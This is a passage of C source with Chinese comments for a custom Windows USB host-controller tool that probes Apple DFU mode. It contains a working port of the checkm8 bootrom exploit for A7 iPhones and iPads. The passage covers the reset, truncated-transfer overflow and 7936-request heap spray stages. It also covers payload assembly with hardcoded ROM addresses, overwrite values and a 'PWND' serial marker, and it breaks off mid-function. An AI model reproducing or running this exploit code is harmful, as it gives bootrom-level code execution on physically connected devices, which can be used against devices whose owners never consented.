    for (i = 0; i < 6; i++) {
        unsigned long d6[2] = { 0, 0 };
        memset(buf, 0, sizeof(buf));
        async_ctrl(0x80, 6, 0x0304, 0x040A, 0xC0, NULL, delays[i], &sent);
        /* 中止会在 EP0 环里留下未完成的 TD，必须重建槽位才能继续发请求
           （libusb 下这是 HCD 自动做的，我们没有那层，得手动来） */
        ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
        memset(buf, 0, sizeof(buf));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0xC0, buf, &cc);
        printf("delay=%4luus sent=%3lu cc=%lu | desc_len=%u tail[0xA6..0xC0]: ",
               delays[i], sent, cc, buf[0]);
        for (k = 0xA6; k < 0xC0; k++) printf("%02X", buf[k]);
        printf("\n");
        if (!alive(&cc)) { printf(">>> 设备失联\n"); return 1; }
    }
    return 0;
}


static void a7_beep(int times);

/* 100% 回放抓包：按 a7replay.bin 的顺序重放请求。
   kind=1：设备自己复位，静默等它回来；
   kind=2：gaster 提示"拔插"的位置，蜂鸣提醒用户操作。 */
static int cmd_replay(unsigned long port, const char *path)
{
    FILE *f = fopen(path, "rb");
    unsigned char *buf;
    long sz;
    int n = 0;
    unsigned long cc = 0;

    if (!f) { printf("打不开 %s\n", path); return 1; }
    fseek(f, 0, SEEK_END); sz = ftell(f); fseek(f, 0, SEEK_SET);
    buf = (unsigned char *)malloc(sz);
    if (!buf || fread(buf, 1, sz, f) != (size_t)sz) { printf("读失败\n"); return 1; }
    fclose(f);
    if (memcmp(buf, "A7RP", 4) != 0) { printf("不是回放表\n"); return 1; }
    n = *(int *)(buf + 4);
    printf("回放 %d 条\n", n);

    a5_reset((int)port);
    g_ctrl_to = 80;           /* 回放：IN 只等 80ms，OUT 走异步 */
    {
        unsigned char *p = buf + 8;
        unsigned char *end = buf + sz;
        int idx = 0;
        while (p + 4 <= end && idx < n) {
            unsigned kind = *(unsigned *)p; p += 4;
            if (kind == 1 || kind == 2) {
                p += 4;   /* 记录里还有一个保留字段 */
                int k, wait = 60;
                char ser[256];
                if (kind == 2) {
                    int gone = 0, t;
                    a7_beep(2);
                    printf("\n>>> 请拔插设备（断开听两声，插回听一声）\n");
                    /* 先等设备断开，再等它回来 —— 不会因为错过 7 秒而失败 */
                    for (t = 0; t < 60; t++) {
                        unsigned long die[2] = { 1, 0x103 };
                        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
                        Sleep(200);
                        ZeroMemory(ser, sizeof(ser));
                        read_serial(ser, sizeof(ser));
                        if (!strstr(ser, "CPID:")) { gone = 1; break; }
                        if ((t % 5) == 4) a7_beep(1);
                    }
                    printf(gone ? "  已断开，等待插回...\n" : "  没等到断开，继续等插回\n");
                    wait = 60;
                } else {
                    printf("  [自动等待设备复位] ");
                    Sleep(600);
                }
                ZeroMemory(ser, sizeof(ser));
                for (k = 0; k < wait; k++) {
                    unsigned long die[2] = { 1, 0x103 };
                    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
                    Sleep(300);
                    ZeroMemory(ser, sizeof(ser));
                    read_serial(ser, sizeof(ser));
                    if (strstr(ser, "CPID:")) break;
                }
                if (kind == 2) a7_beep(1);
                if (!strstr(ser, "CPID:")) {
                    printf("等不到设备，停在第 %d 条\n", idx);
                    free(buf);
                    return 2;
                }
                printf("设备: %s\n", ser);
                idx++;
                continue;
            }
            {
                unsigned delay = *(unsigned *)p; p += 4;
                unsigned char dirn = *p++, rt = *p++, req = *p++;
                unsigned short val = *(unsigned short *)p; p += 2;
                unsigned short widx = *(unsigned short *)p; p += 2;
                unsigned short wlen = *(unsigned short *)p; p += 2;
                unsigned dlen = *(unsigned *)p; p += 4;
                unsigned char *data = p; p += dlen;

                if (delay > 2000) delay = 2000;
                if (delay >= 1000) Sleep(delay / 1000);
                else udelay(delay);

                if (dirn) {
                    static unsigned char ib[0x1000];
                    memset(ib, 0, sizeof(ib));
                    if (wlen == 64 && val == 0x0304) {
                        /* spray 阶段的 leak 探测：发了就中止，不等结果 */
                        unsigned long s2 = 0;
                        async_ctrl(rt, req, val, widx, wlen, NULL, 40, &s2);
                        cc = 1;
                    } else {
                        do_ctrl(rt, req, val, widx, wlen, ib, &cc);
                    }
                } else {
                    /* gaster 对 OUT 是"发了不等"，这里也异步：60µs 后 Stop EP */
                    unsigned long s2 = 0;
                    g_asyncDataLen = dlen;
                    async_ctrl(rt, req, val, widx, wlen, dlen ? data : NULL, 60, &s2);
                    g_asyncDataLen = 0;
                    cc = 1;
                }
                idx++;
                if ((idx % 100) == 0) printf("  [%d/%d]\n", idx, n);
            }
        }
    }
    printf("回放结束\n");
    free(buf);
    return 0;
}

/* 读 DFU 字符串描述符，确认机型/产品名 */
static int cmd_dfuserial(unsigned long port)
{
    unsigned char buf[0x120];
    unsigned long cc = 0;
    int i, n = 0;

    a5_reset((int)port);
    for (n = 0; n <= 8; n++) {
        memset(buf, 0, sizeof(buf));
        do_ctrl(0x80, 6, 0x0300 | n, 0x0409, 0x100, buf, &cc);
        printf("idx=%d cc=%lu len=%u : ", n, cc, buf[0]);
        for (i = 2; i < buf[0] && i < 0xF0; i += 2) if (buf[i]) putchar(buf[i]);
        printf("\n");
    }
    return 0;
}


/* 与 dfutest5 同样的思路，但用 CLRSTATUS 代替 ABORT：
   CLRSTATUS 不会 halt EP0，这样后续 DNLOAD 的失败才能归因到 b54 残留。 */
static int cmd_dfutest6(unsigned long port)
{
    unsigned char buf[0x800];
    unsigned char st[8];
    unsigned long cc = 0, cc2 = 0, sent = 0;
    int i;

    a5_reset((int)port);
    for (i = 0; i < 3; i++) {
        int cut = (i == 0) ? 64 : ((i == 1) ? 0x200 : 0x7C0);
        memset(buf, 0x77, sizeof(buf));
        g_asyncDataLen = (unsigned short)cut;
        cc = async_ctrl(0x21, 1, 0, 0, 0x800, buf, 5000, &sent);
        g_asyncDataLen = 0;
        printf("[%d] 截断 cut=%d sent=%lu cc=%lu | ", i, cut, sent, cc);

        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc2);   /* CLRSTATUS */
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 5, 0, 0, 1, st, &cc2);
        printf("CLRSTATUS cc=%lu GETSTATE=%lu state=%u | ", cc2, cc2, st[0]);

        memset(buf, 0x88, sizeof(buf));
        do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc2);
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc2);
        printf("再 DNLOAD(0x800) cc=%lu status=%u state=%u\n", cc2, st[0], st[4]);

        a5_reset((int)port);
    }
    return 0;
}


/* 验证「传输被打断后 b54 偏移是否残留」：
   DNLOAD(0x800) 只发一部分 → 立刻 ABORT 顶掉 → 再发完整 DNLOAD(0x800)。
   若 b54 残留，第二次会在最后一包 stall；若被正确清零，第二次应完整成功。 */
static int cmd_dfutest5(unsigned long port)
{
    static const int cuts[3] = { 64, 0x200, 0x7C0 };
    unsigned char buf[0x800];
    unsigned char st[8];
    unsigned long cc = 0, cc2 = 0, sent = 0;
    int i;

    a5_reset((int)port);
    for (i = 0; i < 3; i++) {
        int cut = cuts[i];
        memset(buf, 0x77, sizeof(buf));
        g_asyncDataLen = (unsigned short)cut;      /* wLength 仍是 0x800，只发 cut 字节 */
        cc = async_ctrl(0x21, 1, 0, 0, 0x800, buf, 5000, &sent);
        g_asyncDataLen = 0;
        printf("[%d] 部分传输 cut=%d 实际发出=%lu cc=%lu\n", i, cut, sent, cc);

        do_ctrl_out(0x21, 6, 0, 0, 0, NULL, &cc2);  /* ABORT 顶掉 */
        printf("     ABORT cc=%lu\n", cc2);

        memset(buf, 0x88, sizeof(buf));
        do_ctrl_out(0x21, 1, 0, 0, 0x800, buf, &cc2);
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc2);
        printf("     再次 DNLOAD(0x800) cc=%lu status=%u state=%u\n", cc2, st[0], st[4]);

        a5_reset((int)port);                        /* 每轮复位重来 */
    }
    return 0;
}


/* 描述符组合探测：GET_DESCRIPTOR(type, index, wLength) 的边界组合。
   判据：如果某组合之后设备连 GETSTATE 都不回，说明踩到了未处理路径。 */
static int cmd_dfutest4(unsigned long port)
{
    static const unsigned short lens[5] = { 0, 1, 0x12, 0x100, 0xFFFF };
    unsigned char buf[0x200];
    unsigned char st[8];
    unsigned long cc = 0, cc2 = 0;
    int typ, idx, k, bad = 0;

    a5_reset((int)port);
    for (typ = 1; typ <= 7; typ++) {
        for (idx = 0; idx < 12; idx++) {
            for (k = 0; k < 5; k++) {
                memset(buf, 0, sizeof(buf));
                do_ctrl(0x80, 6, (typ << 8) | idx, 0, lens[k], buf, &cc);
                memset(st, 0, sizeof(st));
                do_ctrl(0xA1, 5, 0, 0, 1, st, &cc2);
                if (cc != 1 || cc2 != 1) {
                    printf("type=%d idx=%d len=%u -> cc=%lu alive=%lu state=%u\n",
                           typ, idx, lens[k], cc, cc2, st[0]);
                    bad++;
                }
                if (cc2 != 1) { printf(">>> 设备失去响应，停止\n"); return 0; }
            }
        }
    }
    printf("探测完成，异常组合 %d 个\n", bad);
    return 0;
}


/* DFU 状态机验证：全部使用合法控制传输，不发任何越界数据。
   目的：验证 ROM 里三个猜想
     ① ABORT 只清 pending、不复位 offset
     ② 零长度 DNLOAD 与正常 DNLOAD 的语义差异
     ③ wLength 恰好 0x800 时缓冲无余量
   最坏结果只是设备进 dfuERROR，CLRSTATUS 可回 idle，不会变砖。 */
static int cmd_dfutest(unsigned long port)
{
    unsigned char buf[0x800];
    unsigned long cc = 0;
    int i, st;

    st = a5_reset((int)port);
    if (st < 3) { printf("端口复位/寻址未完成 stage=%d\n", st); return 1; }

    memset(buf, 0, sizeof(buf));
    do_ctrl(0xA1, 5, 0, 0, 1, buf, &cc);
    printf("初始 GETSTATE cc=%lu state=%u\n", cc, buf[0]);

    for (i = 0; i < 3; i++) {
        memset(buf, 0xAA, 0x40);
        do_ctrl_out(0x21, 1, 0, 0, 0x40, buf, &cc);           /* DNLOAD 64B */
        printf("[%d] DNLOAD(64)  cc=%lu ", i, cc);
        memset(buf, 0, sizeof(buf));
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
        printf("GETSTATUS cc=%lu state=%u\n", cc, buf[4]);

        do_ctrl_out(0x21, 6, 0, 0, 0, NULL, &cc);              /* ABORT */
        printf("[%d] ABORT       cc=%lu ", i, cc);
        memset(buf, 0, sizeof(buf));
        do_ctrl(0xA1, 5, 0, 0, 1, buf, &cc);
        printf("GETSTATE cc=%lu state=%u\n", cc, buf[0]);
        if (cc == 4) {
            /* EP0 被 halt：试试总线复位能不能救回来，以及状态是否保留 */
            int st2 = a5_reset((int)port);
            printf("      after reset stage=%d ", st2);
            memset(buf, 0, sizeof(buf));
            do_ctrl(0xA1, 5, 0, 0, 1, buf, &cc);
            printf("GETSTATE cc=%lu state=%u\n", cc, buf[0]);
            memset(buf, 0, sizeof(buf));
            do_ctrl(0x80, 6, 0x0100, 0, 18, buf, &cc);
            printf("      GET_DESC cc=%lu idV=%02X%02X idP=%02X%02X\n",
                   cc, buf[9], buf[8], buf[11], buf[10]);
            break;
        }
    }

    /* 零长度 DNLOAD：正常实现应进入 dnload-sync(6) */
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("DNLOAD(0)     cc=%lu ", cc);
    memset(buf, 0, sizeof(buf));
    do_ctrl(0xA1, 5, 0, 0, 1, buf, &cc);
    printf("GETSTATE cc=%lu state=%u\n", cc, buf[0]);

    /* 收尾 */
    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("CLRSTATUS     cc=%lu\n", cc);
    return 0;
}


static int a5_reset(int port)
{
    ULONG die[2];
    DWORD g = 0;
    unsigned long diag[4] = {0, 0, 0, 0};
    die[0] = (ULONG)port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), diag, sizeof(diag), &g);
    printf("  [reset] stage=%lu portsc=%08lX slot=%lu nt=%08lX\n",
           diag[0], diag[1], diag[2], diag[3]);
    return (int)diag[0];
}

static int a5_wait_idle(const char *tag, int timeoutMs)
{
    int waited = 0, i = 0;
    unsigned long state = 0xFF;
    while (waited < timeoutMs) {
        state = a5_status(tag);
        if (state == 2) return 0;
        Sleep(50);
        waited += 50;
        if (++i > 40) break;
    }
    printf("  >> 等 dfuIDLE 超时（最后 state=%lu）\n", state);
    return -1;
}

/* A5 专用串号探测：固定读字符串描述符索引 4、语言 0x040A。
   不走 read_serial —— 它先读 18 字节设备描述符，这条路径上会"假成功"
   （cc=1 但缓冲全 0），iSerialNumber 拿到 0 就再也读不到。
   刚端口复位完设备要几十毫秒才应答，所以要重试。 */
static int a5_probe_serial(char *out, int max)
{
    static unsigned char b[256];
    unsigned long cc = 0;
    int attempt, i, n, k;

    out[0] = 0;
    for (attempt = 0; attempt < 6; attempt++) {
        ZeroMemory(b, sizeof(b));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, b, &cc);
        if (b[0] > 2 && b[1] == 0x03) {
            n = b[0]; k = 0;
            for (i = 2; i < n && i < 0x3E && k < max - 1; i += 2) {
                unsigned short ch = (unsigned short)(b[i] | (b[i + 1] << 8));
                out[k++] = (ch < 128) ? (char)ch : '.';
            }
            out[k] = 0;
            return k;
        }
        Sleep(100);
    }
    return 0;
}


static int do_ctrl_out(int rt, int req, int val, int idx, int len, const unsigned char *data,
                       unsigned long *pcc)
{
    long long _t0 = now_us();
    static unsigned char inbuf[8192];
    static unsigned char outbuf[128];
    CTRL_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len; q.timeout = 1500;
    memcpy(inbuf, &q, sizeof(q));
    if (len && data) memcpy(inbuf + sizeof(q), data, len);
    DWORD g = 0;
    ZeroMemory(outbuf, sizeof(outbuf));
    int r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + len, outbuf, sizeof(outbuf), &g);
    if (pcc) *pcc = ((CTRL_REQ *)outbuf)->outcc;
    g_lastResid = ((CTRL_REQ *)outbuf)->outresid;
    tlog_row(rt, req, val, idx, len, len, (pcc ? *pcc : 0), now_us() - _t0);
    return r;
}

/* 轮询 DFU 状态直到离开 dfuDNBUSY(4)，返回 bState，-1=超时 */
static int dfu_wait_idle(int tries)
{
    unsigned char s[6];
    unsigned long cc;
    for (int i = 0; i < tries; i++) {
        ZeroMemory(s, sizeof(s));
        do_ctrl(0xA1, 3, 0, 0, 6, s, &cc);
        if (s[4] != 4) return s[4];
        Sleep(10);
    }
    return -1;
}

static void dumphex(const unsigned char *d, int n)
{
    for (int i = 0; i < n && i < 32; i++) printf("%02X ", d[i]);
    printf("\n");
}

static int ioctl(DWORD code, void *in, DWORD inLen, void *out, DWORD outLen, DWORD *got)
{
    DWORD g = 0;
    BOOL ok = DeviceIoControl(h, code, in, inLen, out, outLen, &g, NULL);
    if (got) *got = g;
    return ok ? 0 : (int)GetLastError();
}

static unsigned long rdreg(unsigned long off)
{
    unsigned long v = 0;
    ioctl(IMAG_XHCI_RDREG, &off, sizeof(off), &v, sizeof(v), NULL);
    return v;
}

/* 数据阶段长度可以超过 SETUP 里声明的 wLength。
   A5 的 checkm8 就靠这个：设备按 wLength 分配接收缓冲，
   总线上却多送一截，溢出的字节落进相邻的堆块。 */
static int do_ctrl_out_ex(int rt, int req, int val, int idx, int wlen,
                          const unsigned char *data, int dlen, int timeout,
                          unsigned long *pcc)
{
    long long _t0 = now_us();
    static unsigned char inbuf[8192];
    static unsigned char outbuf[128];
    CTRL_REQ q;
    DWORD g = 0;
    int r;

    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)wlen;
    q.dataLen = (unsigned long)dlen;
    q.timeout = (unsigned long)(timeout & 0xFFFF) | (g_ctrl_noretry ? 0x80000000UL : 0);
    memcpy(inbuf, &q, sizeof(q));
    if (dlen && data) memcpy(inbuf + sizeof(q), data, dlen);
    ZeroMemory(outbuf, sizeof(outbuf));
    r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + dlen, outbuf, sizeof(outbuf), &g);
    if (pcc) *pcc = ((CTRL_REQ *)outbuf)->outcc;
    g_lastResid = ((CTRL_REQ *)outbuf)->outresid;
    tlog_row(rt, req, val, idx, wlen, dlen, (pcc ? *pcc : 0), now_us() - _t0);
    return r;
}


/* ---- gaster 阶段（供 pwnG 复用，顺序可换） ---- */
static int g_reset(unsigned long *pcc) {
    static unsigned char z[0x40];
    unsigned char st[6];
    int k;
    unsigned long cc = 0;
    memset(z, 0, sizeof(z));
    do_ctrl_out(0x21, 1, 0, 0, 16, z, &cc);
    printf("   dnload16 cc=%lu\n", cc);
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("   dnload0  cc=%lu\n", cc);
    for (k = 0; k < 8; k++) {
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("   status state=%u cc=%lu\n", st[4], cc);
        if (st[4] == 8) break;
        Sleep(20);
    }
    do_ctrl_out(0x21, 1, 0, 0, 0x40, z, &cc);
    printf("   dnload64 cc=%lu\n", cc);
    if (pcc) *pcc = cc;
    return 0;
}

static int g_setup(void) {
    unsigned long cc = 0;
    int k;
    static unsigned char z[0x40];
    static unsigned char fill[0x800];      /* 只做垫片，不能用 payload 的内容 */
    memset(z, 0, sizeof(z));
    memset(fill, 'A', sizeof(fill));
    for (k = 0; k < 20; k++) {
        unsigned long sent = 0;
        async_ctrl(0x21, 1, 0, 0, 0x800, fill, 4000, &sent);
        printf("   async sent=0x%lX\n", sent);
        if (sent < 0x640) {
            do_ctrl_out(0x00, 0, 0, 0, (int)(0x640 - sent), fill, &cc);
            printf("   push %lu cc=%lu\n", 0x640 - sent, cc);
            if (cc == 6) return 0;
        }
        do_ctrl_out(0x21, 1, 0, 0, 0x40, z, &cc);
        Sleep(5);
    }
    printf("   SETUP failed\n");
    return 1;
}

static void a7_beep(int times)
{
    int i;
    for (i = 0; i < times; i++) {
        Beep(1400, 140);
        Sleep(90);
    }
}

static int g_spray(int n, int doclr) {
    unsigned long cc = 0;
    int i, bad = 0, gone = 0;
    for (i = 0; i < n; i++) {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        if (cc != 6) bad++;
        if ((i % 50) == 49) {
            unsigned long die[2] = { 1, 0x103 };
            DWORD g = 0;
            char ser[256];
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            ZeroMemory(ser, sizeof(ser));
            read_serial(ser, sizeof(ser));
            if (!strstr(ser, "CPID:")) { gone = 1; printf("   i=%d 设备失联\n", i); break; }
            printf("   i=%d non-stall=%d\n", i + 1, bad);
        }
    }
    if (doclr) {
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        printf("   clr_status cc=%lu\n", cc);
    }
    printf("   spray done, non-stall=%d gone=%d\n", bad, gone);
    return gone;
}

/* ================== A7（S5L8960）：iPhone 5s / iPad Air ==================
   严格照 0x7ff/gaster 的 checkm8_stage_{reset,setup,spray,patch} 写：
       RESET -> SETUP -> SPRAY(7936) -> PATCH
   和 A6 的差别：
     · payload 是 64 位 notA9（不是 armv7）
     · overwrite 只有 0x30 字节，callback 在 +0x20，值 0x180380000
     · spray 是 7936 次 0x02/0x03 wIndex=0x80（每次都必须 STALL）
   gaster 采用 Apache-2.0，payload 二进制原样嵌入、未修改。 */

static void a7_put64(unsigned char *p, unsigned long long v) { memcpy(p, &v, 8); }

static int a7_dfu_state(void)
{
    unsigned char b[8];
    unsigned long cc = 0;
    ZeroMemory(b, sizeof(b));
    do_ctrl(0xA1, 3, 0, 0, 6, b, &cc);
    return (cc == 1) ? (int)b[4] : -1;
}

/* 零长度 DNLOAD + 连读三次状态，期望 MANIFEST_SYNC(6) → MANIFEST(7) → WAIT_RESET(8) */
static int a7_wait_reset(void)
{
    unsigned long cc = 0;
    int s1, s2, s3;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    s1 = a7_dfu_state();
    s2 = a7_dfu_state();
    s3 = a7_dfu_state();
    return (s1 == 6 && s2 == 7 && s3 == 8);
}

static int a7_pwn(unsigned long port, int leakOverride, int sprayDelayUs)
{
    unsigned long die[2], cc = 0, sent = 0;
    char ser[256];
    static unsigned char zeros[0x800];
    static unsigned char data[0x800];
    unsigned char ow[0x30];
    int i, ok, guard, tries;
    int LEAK = (leakOverride > 0) ? leakOverride : 7936;
    if (sprayDelayUs <= 0) sprayDelayUs = 300;   /* 给设备侧留处理时间 */
    const unsigned long PAD = 0x5C0;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(data, sizeof(data));

    die[0] = port; die[1] = 0x103;
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(200);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7，停手\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经是 pwned DFU\n"); return 0; }

    /* ---------------- 1. RESET ---------------- */
    printf("[1/4] reset\n");
    /* 只有当设备停在 ERROR 时才清状态：在 dfuIDLE 下发 CLR_STATUS 是非法的，
       反而会把设备推进错误状态（上一轮就是这么把好好的设备搞卡的）。 */
    {
        int st0 = a7_dfu_state();
        printf("  开工状态=%d\n", st0);
        /* 上一轮跑到一半会停在 5（DNLOAD-IDLE）：先把这次下载收尾（零长度 DNLOAD
           推到 WAIT_RESET），再端口复位，就能回到干净的 2，不用断电。 */
        if (st0 == 5) {
            int k;
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
            Sleep(250);
            for (k = 0; k < 4; k++) { st0 = a7_dfu_state(); if (st0 == 8) break; Sleep(120); }
            printf("  收尾到状态=%d，端口复位\n", st0);
            tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(400);
            st0 = a7_dfu_state();
            printf("  复位后状态=%d\n", st0);
        }
        if (st0 != 2 && st0 != -1) {
            do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);     /* DFU_CLR_STATUS */
            Sleep(120);
            printf("  清错误 cc=%lu 之后状态=%d\n", cc, a7_dfu_state());
        }
    }
    ok = 0;
    for (tries = 0; tries < 3 && !ok; tries++) {
        do_ctrl_out(0x21, 1, 0, 0, 16, zeros, &cc);
        printf("  dnload16 cc=%lu\n", cc);
        if (a7_wait_reset()) { ok = 1; break; }
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);   /* DFU_CLR_STATUS */
        Sleep(300);
    }
    if (!ok) { printf("  reset 阶段失败\n"); return 2; }
    do_ctrl_out(0x21, 1, 0, 0, 64, zeros, &cc);
    printf("  dnload64 cc=%lu\n", cc);

    /* ---------------- 2. SETUP ----------------
       发 0x800 的截断传输，再用 00/00 补上剩下的 PAD-sent 字节，
       这次补发必须被 STALL —— 这就是溢出点。 */
    printf("[2/4] setup\n");
    ok = 0;
    {
        /* 关键：这次 0x800 的传输必须"传一半就被掐断"（sent < 0x5C0），
           然后用 00/00 补剩下的字节，补发才可能 STALL —— 那就是溢出点。
           所以超时要自适应：全传完了说明掐晚了→缩短；一点没传→加长。 */
        unsigned long tmo = 400;
        for (i = 0; i < 80 && !ok; i++) {
            unsigned long c2 = 0;
            g_asyncDataLen = 0x800;
            cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, tmo, &sent);
            g_asyncDataLen = 0;
            if ((cc == 1 || cc == 13 || cc == 26 || cc == 27) && sent < PAD) {
                do_ctrl_out(0x00, 0x00, 0, 0, (int)(PAD - sent), zeros, &c2);
                if (c2 == 6) { ok = 1; break; }
                tmo += 100;
            } else {
                do_ctrl_out(0x21, 1, 0, 0, 64, zeros, &c2);
                if (sent == 0)      tmo += 200;
                else if (sent >= PAD) { if (tmo > 150) tmo -= 100; }
                else                tmo += 100;
            }
        }
    }
    printf("  setup %s  sent=0x%lX\n", ok ? "OK" : "失败", sent);
    if (!ok) return 3;

    /* ---------------- 3. SPRAY ---------------- */
    printf("[3/4] spray %d\n", LEAK);
    for (i = 0; i < LEAK; i++) {
        guard = 0;
        do {
            cc = 0;
            do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        } while (cc != 6 && ++guard < 8);
        if (cc != 6) { printf("  第 %d 次没 STALL（cc=%lu），停\n", i, cc); return 4; }
        /* 密集探针：找出"第几次之后 DFU 状态机不再回应"的临界点 */
        if (getenv("A7_PROBE")) {
            static const int at[] = {1, 2, 5, 10, 20, 50, 100, 200, 400, 800, 1600, 3200};
            int k, hit = 0;
            for (k = 0; k < (int)(sizeof(at) / sizeof(at[0])); k++)
                if (i + 1 == at[k]) hit = 1;
            if (hit) {
                unsigned char pb[8];
                unsigned long pc2 = 0;
                if (getenv("A7_NOOP_PROBE")) {
                    unsigned long d2[2] = {0, 0};
                    ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
                    printf("  (第 %d 次后先 NOOP 重建环 cc=%lu)\n", i + 1, d2[0]);
                }
                ZeroMemory(pb, sizeof(pb));
                do_ctrl(0xA1, 3, 0, 0, 6, pb, &pc2);
                printf("  第 %d 次后 GET_STATUS cc=%lu\n", i + 1, pc2);
            }
        }
        /* macOS 的 USB 栈在每次 STALL 之后会自动清 halt，我们只做了主机侧 Reset EP。
           补一条 ClearFeature，验证"设备侧 halt 没清"这个假设。 */
        if (getenv("A7_CLRFEAT")) {
            unsigned long c1 = 0;
            do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &c1);
        }
        /* 不再插探针：喷的过程中任何额外请求都会把设备推向饱和 */
        udelay(sprayDelayUs);
        if ((i % 1000) == 999) printf("  %d\n", i + 1);
    }
    /* 照 gaster：喷完不插任何请求，直接进 patch。
       它那句 CLR_STATUS 是"发了不看结果"，而我们的驱动在超时后会去恢复端点，
       反而把 EP0 弄坏 —— 所以这里干脆不发。 */

    /* gaster 的 CLR_STATUS 是"发了不等"（抓包里 status=-115 EINPROGRESS）。
       同步发会走进驱动的超时恢复路径、把 EP0 弄坏；这里改成异步，发出即继续。 */
    if (!getenv("A7_NO_CLRSTATUS")) {
        unsigned long s2 = 0;
        async_ctrl(0x21, 4, 0, 0, 0, NULL, 30, &s2);
        printf("  clr_status(异步,不等结果) sent=%lu\n", s2);
    }

    /* 但我们的实测是：喷完之后 EP0 被 HALT，什么都发不进去。
       端口复位能救活 EP0，而且不丢 DFU 状态和 SRAM —— 那就先复位再做 overwrite。 */
    if (getenv("A7_RESET_AFTER_SPRAY")) {
        printf("  喷后端口复位救 EP0 ...\n");
        tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(400);
        printf("  复位后状态=%d\n", a7_dfu_state());
    }

    /* ---------------- 4. PATCH ---------------- */
    printf("[4/4] patch\n");
    {
        int body    = g_a7_notA9_sz;                  /* 104 */
        int hsz     = g_a7_handler_struct_sz;         /* 56 */
        int psz     = (int)sizeof(g_a7_payload_notA9) - body;   /* 112 */
        int hbodysz = (int)sizeof(g_a7_handler) - hsz;         /* 192 */
        unsigned char *p;
        int off = 0;

        /* 布局与 gaster 一致：payload 体 → notA9 结构 → handler 体 → handle 结构 */
        memcpy(data + off, g_a7_payload_notA9, psz); off += psz;

        p = data + off;
        memcpy(p, " PWND:[checkm8]", 15);
        a7_put64(p + 16, 0x1800E1000ULL - hbodysz - hsz);      /* payload_dest */
        a7_put64(p + 24, 0x180086CA0ULL);                      /* dfu_handle_bus_reset */
        a7_put64(p + 32, 0x180086C70ULL);                      /* dfu_handle_request */
        a7_put64(p + 40, (unsigned long long)(psz + body));    /* payload_off */
        a7_put64(p + 48, (unsigned long long)(hbodysz + hsz)); /* payload_sz */
        a7_put64(p + 56, 0x10000ED50ULL);                      /* memcpy_addr */
        a7_put64(p + 64, 0x180086CDCULL);                      /* gUSBSerialNumber */
        a7_put64(p + 72, 0x10000BFECULL);                      /* usb_create_string_descriptor */
        a7_put64(p + 80, 0x180080562ULL);                      /* usb_serial_number_string_descriptor */
        a7_put64(p + 88, 0x100005CE0ULL);                      /* patch_addr */
        off += body;

        memcpy(data + off, g_a7_handler, hbodysz); off += hbodysz;

        p = data + off;
        a7_put64(p + 0,  0x10000CFB4ULL);   /* handle_interface_request */
        a7_put64(p + 8,  0x180380000ULL);   /* insecure_memory_base */
        a7_put64(p + 16, 0x6578656365786563ULL);  /* EXEC_MAGIC */
        a7_put64(p + 24, 0x646F6E65646F6E65ULL);  /* DONE_MAGIC */
        a7_put64(p + 32, 0x6D656D636D656D63ULL);  /* MEMC_MAGIC */
        a7_put64(p + 40, 0x10000ED50ULL);   /* memcpy_addr */
        a7_put64(p + 48, 0x10000CC78ULL);   /* usb_core_do_transfer */
        off += hsz;

        printf("  patch 数据 %d 字节\n", off);

        /* overwrite：0x30，callback 在 +0x20。
           gaster 用"返回 STALL"当确认信号，但那只是确认 —— 如果数据阶段已经发出去、
           只有状态阶段没应答，我们这边同样会拿到 4(Transaction Error)。
           所以这里不把 6 当硬门槛：6 最好，1/4 也继续发 patch 试试。 */
        ZeroMemory(ow, sizeof(ow));
        a7_put64(ow + 0x20, 0x180380000ULL);
        if (getenv("A7_SKIP_OW")) {
            /* 对照实验：跳过 overwrite，看喷完之后设备还能不能正常收 DNLOAD */
